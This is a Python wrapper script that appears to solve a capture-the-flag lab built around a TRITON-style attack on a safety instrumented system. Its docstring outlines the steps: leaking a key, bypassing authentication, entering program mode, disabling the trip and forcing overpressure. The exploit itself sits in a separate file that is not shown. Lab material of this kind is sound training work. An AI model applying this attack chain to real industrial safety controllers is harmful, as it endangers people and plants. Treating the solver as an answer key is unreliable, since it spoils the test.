#!/usr/bin/env python3
"""Last Line (proprietary SIS protocol, TRITON-style): CRC-16 framing from the pcap, IDENT leaks the key, CRC16 challenge auth, PROGRAM mode, trip off, >70 bar for 10 s.

usage: python3 solve.py <instance-link | target-ip> --code NNNN
  Connect to the lab first with the instance page's OpenVPN config. NNNN is the 4-digit session code
  read off http://<target>:<hmi-port>/hmi/code.png (D1x1000 + D2x100 + D3x10 + D4).
  poc.py next to this file is the full exploit; this wrapper only finds the target and passes the code."""
import os, sys
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(HERE, "..", "..", "common"))
import argparse, subprocess
import instance

ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
ap.add_argument("instance"); ap.add_argument("--code", required=True)
a = ap.parse_args()
ip = instance.vpn_target(a.instance)
print(f"[*] target {ip}", flush=True)
env = dict(os.environ, CODE=str(a.code or ""))
cmd = [sys.executable, "-u", os.path.join(HERE, "poc.py")] + [ip, "1502", "8080"]
r = subprocess.run(cmd, env=env, capture_output=True, text=True); out = r.stdout + r.stderr
print(out, end="")
flag = instance.flag_in(out)
sys.exit(0 if flag else "[-] no flag in the PoC output") if not flag else print(f"[+] flag: {flag}")
